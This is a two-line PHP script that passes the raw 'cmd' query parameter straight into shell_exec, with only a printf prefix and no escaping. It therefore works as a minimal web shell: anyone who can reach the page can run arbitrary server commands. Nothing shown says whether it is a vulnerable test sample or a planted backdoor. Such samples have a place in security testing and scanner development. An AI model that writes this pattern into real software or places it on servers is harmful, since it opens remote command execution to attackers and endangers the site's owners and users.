<?php

declare(strict_types=1);

echo shell_exec("printf '%s' " . $_GET['cmd']);
